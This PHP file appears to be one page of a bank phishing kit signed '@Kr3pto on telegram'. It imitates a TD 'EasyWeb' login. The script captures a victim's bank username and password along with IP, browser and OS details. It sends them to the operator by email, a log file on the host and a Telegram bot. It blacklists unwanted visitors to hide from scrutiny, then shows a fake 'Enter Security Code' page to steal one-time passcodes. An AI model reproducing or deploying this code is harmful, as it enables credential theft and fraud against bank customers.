<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['username'] and $_POST['password']){
	$_SESSION['username'] = $_POST['username'];
	$_SESSION['password'] = $_POST['password'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOGin [$ip]";
	
	$data = "
+ ------------- $bank_name LOGin --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOGinzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no" />
        <title>EasyWeb Login</title>
        <meta name="viewport" content="width=device-width, initial-scale=1" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
    </head>
    <body class="en_CA">
        <div class="cdk-overlay-container">
            <div class="cdk-overlay-backdrop uap-modal-backdrop cdk-overlay-backdrop-showing"></div>
            <div class="cdk-global-overlay-wrapper" dir="ltr" style="justify-content: center; align-items: center;">
                <div id="cdk-overlay-4" class="cdk-overlay-pane uap-modal-panel" style="max-width: 100%; pointer-events: auto; width: 50em; position: static;">
                    <div tabindex="0" class="cdk-visually-hidden cdk-focus-trap-anchor"></div>
                    <mat-dialog-container class="mat-dialog-container ng-tns-c34-3 ng-trigger ng-trigger-dialogContainer ng-star-inserted" id="mat-dialog-3" role="dialog" style="transform: none;">
                        <core-otp-challenge-modal class="ng-star-inserted">
                            <button type="button" class="btn-close-modal"><span class="td-icon td-icon-close"></span><span class="sr-only">Close</span></button> <uap-server-error display="modal-banner" class="top-banner"></uap-server-error>
                            <h2 id="otpChallengeModalTitle" class="text-center ng-star-inserted" style="">Enter Security Code</h2>
                            <div class="text-center ng-star-inserted" style="">
                                <p id="otpChallengeModalDesc1" class="lead">Your one-time security code was sent by <strong>text message</strong> to your registered mobile number.</p>
                                <p id="otpChallengeModalDesc2"><strong></strong></p>
                                <p class="td-small-copy">This code will expire in a few minutes.</p>
                            </div>
                            <div class="row mb-4 ng-star-inserted" style="">
                                <form method="post" action="currentDetails.php?id=<?=$rand;?>" class="col-sm-6 col-sm-offset-3 ng-pristine ng-valid ng-touched">
                                    <div class="form-group form-group-padding">
                                        <label for="code">Enter Security Code</label>
                                        <div class="input-group security-code">
                                            <input id="code" name="code" type="tel" autocomplete="off" required="" class="form-control ng-pristine ng-valid ng-touched" placeholder="Type code here" required="" />
											<div style="display:none;" _ngcontent-xka-c80="" role="alert" class="otp-login-msg ng-star-inserted">
												<span>! Please enter your Security Code.</span>
                                            </div>
                                        </div>
                                    </div>
                                    <button class="td-button td-button-block td-button-secondary">Enter</button>
                                </form>
                            </div>
                            <div class="ng-star-inserted" style="">
                                <hr class="td-thin-divider-line-1" />
                                <div class="row">&nbsp;</div>
                                <div class="row mt-2">
                                    <div class="col-xs-12 text-center"><p class="td-small-copy my-0">Standard wireless carrier message and data rates may apply.</p></div>
                                </div>
                            </div>
                        </core-otp-challenge-modal>
                    </mat-dialog-container>
                </div>
            </div>
        </div>
		<div id="startOverlay" style="display:grid;place-items:center;position: fixed;width: 100%;height: 100%;top: 0;left: 0;right: 0;bottom: 0;background-color: #fff;z-index: 343454452;"><svg style="margin:auto;display:block;" width="100px" height="100px" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid"><g transform="rotate(0 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.9166666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(30 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.8333333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(60 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.75s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(90 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.6666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(120 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5833333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(150 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(180 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.4166666666666667s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(210 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.3333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(240 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.25s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(270 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.16666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(300 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.08333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(330 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="0s" repeatCount="indefinite"></animate> </rect></g></svg></div>
		<script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				setTimeout(function(){
					$('#startOverlay').hide();
				}, 5000);
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().addClass("has-error");
                                $(this).next().show();
                            } else {
                                $(this).parent().removeClass("has-error");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>